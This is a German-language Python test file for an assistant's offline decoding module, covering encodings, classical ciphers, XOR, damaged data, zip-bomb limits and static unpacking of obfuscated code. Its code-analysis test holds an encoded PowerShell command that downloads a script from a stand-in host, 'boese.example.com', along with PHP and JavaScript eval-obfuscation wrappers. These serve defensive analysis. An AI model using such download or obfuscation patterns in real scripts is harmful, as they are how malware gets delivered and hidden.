"""Dechiffrier-Labor (Owner, 17.12.2026): Kodierungen, Ketten, Chiffren, Beschaedigtes, Code - alles ohne Netz."""
from __future__ import annotations

import base64
import codecs
import gzip
import threading
import zlib

from assistant import dechiffrieren as D

EN = "Meet me at the old bridge tomorrow at dawn. The secret password is blue falcon and we attack at noon."
DE = "Wir treffen uns morgen um acht Uhr am alten Bahnhof. Das geheime Passwort ist blauer Falke, bitte nicht vergessen."


def _bestes(eingabe, **kw):
    r = D.entschluesseln(eingabe, budget_s=kw.pop("budget_s", 6.0), **kw)
    assert r["kandidaten"], r
    return r, r["kandidaten"][0]


def _vig(t, k):
    aus, i = [], 0
    for c in t:
        if c.isascii() and c.isalpha():
            b = 65 if c.isupper() else 97
            aus.append(chr((ord(c) - b + ord(k[i % len(k)].lower()) - 97) % 26 + b))
            i += 1
        else:
            aus.append(c)
    return "".join(aus)


def test_einfache_und_verschachtelte_kodierungen():
    faelle = {
        base64.b64encode(EN.encode()).decode(): ["base64"],
        DE.encode().hex(): ["hex"],
        base64.b64encode(gzip.compress(base64.b64encode(EN.encode()))).decode(): ["base64", "gzip", "base64"],
        base64.b32encode(EN.encode()).decode(): ["base32"],
        " ".join(f"{b:08b}" for b in b"flag{nova_rocks}"): ["binaer"],
        "Hallo%20Welt%21%20Das%20ist%20%C3%BCberraschend": ["url"],
    }
    for eingabe, kette in faelle.items():
        _r, k = _bestes(eingabe)
        assert [s["id"] for s in k["kette"]] == kette, (eingabe[:30], k["kette"])
        assert k["wert"] >= 0.6


def test_klassische_chiffren_werden_geknackt():
    _r, k = _bestes(codecs.encode(EN, "rot13"))
    assert k["text"] == EN and k["kette"][0]["id"] == "caesar"
    caesar = "".join(chr((ord(c) - 97 + 7) % 26 + 97) if c.islower() else chr((ord(c) - 65 + 7) % 26 + 65)
                     if c.isupper() else c for c in DE)
    _r, k = _bestes(caesar)
    assert k["text"] == DE and "7" in k["kette"][0]["notiz"]
    _r, k = _bestes(_vig(EN + " " + EN, "LEMON"))
    assert k["text"].startswith(EN) and "LEMON" in k["kette"][0]["notiz"]
    _r, k = _bestes(DE[::-1])
    assert k["text"] == DE


def test_xor_mit_einem_byte_und_mit_schluessel():
    _r, k = _bestes(base64.b64encode(bytes(b ^ 0x5A for b in EN.encode())).decode())
    assert [s["id"] for s in k["kette"]] == ["base64", "xor1"] and k["text"] == EN
    geheim = bytes(b ^ b"Nova"[i % 4] for i, b in enumerate((EN + " " + DE).encode())).hex()
    _r, k = _bestes(geheim)
    assert [s["id"] for s in k["kette"]] == ["hex", "xor"] and k["text"].startswith(EN)
    assert "Nova" in k["kette"][-1]["notiz"]


def test_beschaedigte_daten_so_gut_wie_moeglich():
    _r, k = _bestes(base64.b64encode(EN.encode()).decode()[:-5] + "#!")
    assert k["text"].startswith(EN[:60]) and k["kette"][0]["notiz"] == "repariert"
    abgeschnitten = base64.b64encode(zlib.compress((DE * 3).encode())[:-20]).decode()
    _r, k = _bestes(abgeschnitten)
    assert [s["id"] for s in k["kette"]] == ["base64", "zlib"] and k["text"].startswith(DE[:50])
    assert "abgeschnitten" in k["kette"][-1]["notiz"]
    aus, notiz = D.d_hex(b"48616c6c6f2")
    assert aus == b"Hallo" and "fehlte" in notiz


def test_morse_brainfuck_und_esoterisches():
    rueck = {v: k for k, v in D._MORSE.items()}
    morse = " / ".join(" ".join(rueck[c] for c in w) for w in "SOS HILFE KOMMT".split())
    _r, k = _bestes(morse)
    assert k["text"] == "SOS HILFE KOMMT"
    bf = "++++++++[>++++[>++>+++>+++>+<<<<-]>+>+>->>+[<]<-]>>.>---.+++++++..+++.>>.<-.<.+++.------.--------.>>+.>++."
    _r, k = _bestes(bf)
    assert k["text"].startswith("Hello World!")
    # Endlosschleife: begrenzt, haengt nie
    assert D.brainfuck("+[]", max_schritte=10_000) == b""


def test_ehrlich_bei_hash_und_starker_verschluesselung():
    r = D.entschluesseln("5f4dcc3b5aa765d61d8327deb882cf99", budget_s=2.0)
    assert "MD5" in r["analyse"].get("hash", "") and "Einbahn" in r["analyse"]["einschaetzung"]
    zufall = bytes((i * 167 + 13) % 256 for i in range(4096))
    r = D.entschluesseln(zufall, budget_s=2.0)
    assert "nicht zu knacken" in r["analyse"]["einschaetzung"]
    assert not r["kandidaten"] or r["kandidaten"][0]["wert"] < 0.35


def test_ereignisse_fuer_die_anzeige_und_abbruch():
    ereignisse = []
    D.entschluesseln(base64.b64encode(EN.encode()).decode(), melde=ereignisse.append, budget_s=3.0)
    arten = [e["art"] for e in ereignisse]
    assert arten[0] == "analyse" and arten[-1] == "fertig" and "versuch" in arten and "treffer" in arten
    assert all("t" in e for e in ereignisse)
    stopp = threading.Event()
    stopp.set()
    r = D.entschluesseln(_vig(EN * 3, "GEHEIM"), abbruch=stopp, budget_s=30)
    assert r["dauer"] < 1.0


def test_zip_bombe_wird_gekappt():
    bombe = zlib.compress(b"\x00" * (D.MAX_AUSGABE * 3))
    aus, _notiz = D.d_zlib(bombe)
    assert len(aus) <= D.MAX_AUSGABE


def test_mit_schluessel_vom_menschen_oder_gehirn():
    assert D.mit_schluessel(_vig(EN, "LEMON"), "vigenere", "lemon")["text"] == EN
    assert D.mit_schluessel(bytes(b ^ 0x2A for b in EN.encode()), "xor", "0x2a")["text"] == EN
    geheim_alphabet = "qwertyuiopasdfghjklzxcvbnm"
    tab = {chr(97 + i): geheim_alphabet[i] for i in range(26)}
    geheim = "".join(tab.get(c, c) if c.islower() else tab.get(c.lower(), c).upper() if c.isalpha() else c for c in EN)
    assert D.mit_schluessel(geheim, "ersetzung", geheim_alphabet)["text"] == EN
    try:
        D.mit_schluessel("abc", "ersetzung", "zu kurz")
    except ValueError as exc:
        assert "26" in str(exc)
    else:
        raise AssertionError("ungueltiger Schluessel wurde angenommen")


def test_code_wird_statisch_entpackt_nie_ausgefuehrt():
    ps = "powershell -NoP -EncodedCommand " + base64.b64encode(
        'Write-Host "Hallo"; Invoke-WebRequest http://boese.example.com/x.ps1'.encode("utf-16-le")).decode()
    r = D.code_analysieren(ps)
    assert "PowerShell" in r["sprachen"] and "boese.example.com" in r["entpackt"][0]["aus"]
    assert r["spuren"]["Adressen"] == ["http://boese.example.com/x.ps1"]
    php = "<?php eval(gzinflate(base64_decode('" + base64.b64encode(
        zlib.compress(b'echo "geheim";')[2:-4]).decode() + "'))); ?>"
    assert D.code_analysieren(php)["entpackt"][0]["aus"] == 'echo "geheim";'
    js = ("eval(function(p,a,c,k,e,d){return p}('0(\"1 2\");',3,3,'alert|Hallo|Welt'.split('|'),0,{}))")
    assert D.code_entpacken(js)[0]["aus"] == 'alert("Hallo Welt");'
    assert D.code_entpacken("String.fromCharCode(72,105)")[0]["aus"] == "Hi"


def test_dateityp_und_lesbarkeit():
    assert D.dateityp(b"\x89PNG\r\n\x1a\n....")["name"] == "PNG-Bild"
    assert D.lesbarkeit(gzip.compress(b"x" * 50))[0] < 0.5        # Behaelter: der Inhalt soll gewinnen
    assert D.lesbarkeit(EN)[0] > D.lesbarkeit("xq zvj kpw qqz mnb trrw")[0]
    assert D.lesbarkeit('{"a": 1, "b": [2, 3]}')[0] >= 0.9
